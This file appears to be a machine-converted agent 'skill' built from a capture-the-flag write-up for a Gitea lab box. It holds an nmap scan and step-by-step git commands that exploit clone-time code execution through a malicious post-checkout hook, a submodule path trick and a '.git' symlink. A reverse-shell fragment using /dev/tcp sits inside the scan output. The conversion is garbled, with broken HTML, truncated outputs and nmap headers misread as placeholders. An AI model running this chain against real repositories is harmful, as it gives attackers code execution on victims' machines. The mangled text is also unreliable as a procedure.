---
id: challenge-git-df7e1e
name: Git
description: Public ctf 11 write-up for Git.
category: misc
triggers: [git, general, ctf 11]
tools: [nmap, curl, netcat, python, strings, file, hashcat, john, git, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-7225a18495ea
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# Git

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-7225a18495ea.json` (`TECH-2ED5A0E4D8396193`)
**Source validation:** `imported`

## When to use

- Git
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Sat Jul 26 14:54:50 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.39s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT STATE SERVICE VERSION
3000/tcp open http Golang net/http server
|_http-title: Git
| fingerprint-strings:
| GenericLines, Help, RTSPRequest:
| HTTP/1.1 400 Bad Request
| Content-Type: text/plain; charset=utf-8
| Connection: close
| Request
| GetRequest:
| HTTP/1.0 200 OK
| Cache-Control: max-age=0, private, must-revalidate, no-transform
| Content-Type: text/html; charset=utf-8
| Set-Cookie: i_like_gitea=cf4e58157228cad5; Path=/; HttpOnly; SameSite=Lax
| Set-Cookie: _csrf=S4beFhdekkSiiBs3ymKhrH4wcQM6MTc1MzUwNTc5MTI2NDY3NzUwMA; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
| X-Frame-Options: SAMEORIGIN
| Date: Sat, 26 Jul 2025 04:56:31 GMT
|

html

|

|

|

|

Git

|

\n

\n

\n\t

\n\t

Git

\n\t

& /dev/tcp/{target_ip}/443 0>&1
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook] └─$ git add y/hooks/post-checkout ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook] └─$ git commit -m "post-checkout" [main (root-commit) 1bdd6c8] post-checkout 1 file changed, 1 insertion(+) create mode 100755 y/hooks/post-checkout ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/hook] └─$ git push Username for 'http://{target_ip}:3000': wither Password for 'http://wither@{target_ip}:3000': Enumerating objects: 5, done. Cou

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled] └─$ git clone http://{target_ip}:3000/wither/captain.git Cloning into 'captain'... warning: You appear to have cloned an empty repository. ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled] └─$ cd captain

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git submodule add --name x/y http://{target_ip}:3000/wither/hook.git A/modules/x Cloning into '/home/wither/Templates/htb-labs/Compiled/captain/A/modules/x'... remote: Enumerating objects: 5, done. remote: Counting objects: 100% (5/5), done. remote: Total 5 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0) Receiving objects: 100% (5/5), done. ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git commit -m "add-

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ printf ".git" > dotgit.txt ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git hash-object -w --stdin dot-git.hash ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ printf "120000 %s 0\ta\n" "$(cat dot-git.hash)" > index.info ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git update-index --index-info < index.info

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git commit -m "add-symlink" [main db7ed38] add-symlink 1 file changed, 1 insertion(+) create mode 120000 a ┌──(wither㉿localhost)-[~/Templates/htb-labs/Compiled/captain] └─$ git push Username for 'http://{target_ip}:3000': wither Password for 'http://wither@{target_ip}:3000': Enumerating objects: 8, done. Counting objects: 100% (8/8), done. Delta compression using up to 2 threads Compressing objects: 100% (5/5), done. Writing objec

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `SAMEORIGIN`, `GMT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
